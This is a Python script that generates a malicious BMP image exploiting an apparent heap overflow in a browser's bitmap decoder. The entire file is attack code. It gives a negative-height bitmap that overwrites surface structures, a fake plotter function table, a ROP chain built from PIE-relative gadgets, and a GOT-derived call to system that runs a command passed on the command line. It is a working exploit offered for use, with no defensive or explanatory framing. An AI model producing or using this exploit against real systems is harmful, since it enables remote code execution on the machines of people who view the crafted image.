import sys, struct

# Payload for the attacker-page layout: the browser follows a 302 redirect to the
# image. Offsets below are relative to BUF, the decoded pixel buffer.
base = int(sys.argv[1], 16); out = sys.argv[2]; cmd = sys.argv[3]
# 4 * rows must cover the distance from BUF up to the furthest written cell;
# the value is measured for this build and load path, not a constant of the bug.
rows = 130000
FIELD, CHUNK, LAND = 0x6914c, 0x6910c, 0x6954c

# PIE-relative gadgets.
G = [('pop_eax', 0xa2300), ('pop_ecx', 0x7c263), ('pop_ebp', 0x15849),
     ('mov_ecx_eax', 0x1a8881), ('mov_eax_eax', 0xc60b8), ('add_eax_ebp', 0xaa457),
     ('call_eax', 0x14019), ('lea_ecx', 0x1a95e), ('hop', 0xc7e77)]
g = dict((k, base + v) for k, v in G)
GOT = 0x46bdb8
FOPEN_OFF = 0x7a560
SYSTEM_OFF = 0x521a0
BSS = 0x4a0000

# The real plotter table entries, copied into the fake table: the redirect path
# flushes pending drawing through the same table before the bitmap call, so every
# slot has to stay valid.
tab = [0x264f80, 0x2654e0, 0x268560, 0x264fa0, 0x268870, 0x264f50, 0x265d50,
       0x2665b0, 0x265a70, 0x265b50, 0x268ff0, 0x269380, 0x2689b0, 0x265b60,
       0x268a70, 0x268440, 0x2687b0, 0x266060, 0x266520, 0x2662c0, 0x265e90]

chain = []
b = cmd.encode() + b'\x00'
b = b + b'\x00' * ((4 - len(b) % 4) % 4)
for i in range(0, len(b), 4):
    chain += [g['pop_ecx'], (base + BSS + i) & 0xffffffff, g['pop_eax'],
              struct.unpack('<I', b[i:i + 4])[0], g['mov_ecx_eax']]
chain += [g['pop_eax'], (base + GOT) & 0xffffffff, g['mov_eax_eax'], g['pop_ebp'],
          (SYSTEM_OFF - FOPEN_OFF) & 0xffffffff, g['add_eax_ebp']]
chain += [g['call_eax'], (base + BSS) & 0xffffffff, 0xdeadbeef]

cells = {}
# OR 0x180 into the destination surface's plotter_fns: its value has bits 7 and 8
# clear, so the field becomes A = F + 0x180, a zeroed area of the heap.
cells[FIELD] = 0x180
# Fake table: copy all entries, slot 0x28 (bitmap) becomes lea esp,[ecx-4]; ret.
for i, v in enumerate(tab):
    cells[0x68630 + 4 * i] = g['lea_ecx'] if i == 10 else base + v
# ret pops the chunk size at surface-4 (0x50); hop gadget must be OR-compatible with it.
hop = g['hop']
assert hop & 0x50 == 0x50, hex(hop)
cells[CHUNK] = hop & ~0x50 & 0xffffffff
for j, v in enumerate(chain):
    cells[LAND + 4 * j] = v

# BMP: width 1, height -0x40000001 (reversed, huge), BITFIELDS with identity masks.
# The sweep writes upward from BUF, so it reaches the surfaces above the buffer.
pix = rows * 4
size = 14 + 56 + 16 + pix
d = bytearray(size)
d[0:2] = b'BM'
struct.pack_into('<IHHI', d, 2, size, 0, 0, 14 + 56)
struct.pack_into('<IiiHHIIiiII', d, 14, 56, 1, -0x40000001, 1, 32, 3, pix, 0, 0, 0, 0)
struct.pack_into('<IIII', d, 54, 0xff, 0xff00, 0xff0000, 0xff000000)
for off, val in cells.items():
    assert off % 4 == 0 and off + 4 <= pix, hex(off)
    struct.pack_into('<I', d, 70 + off, val & 0xffffffff)
open(out, 'wb').write(d)
print('wrote', out, 'base', hex(base), 'cmd', cmd, 'chainlen', len(chain))
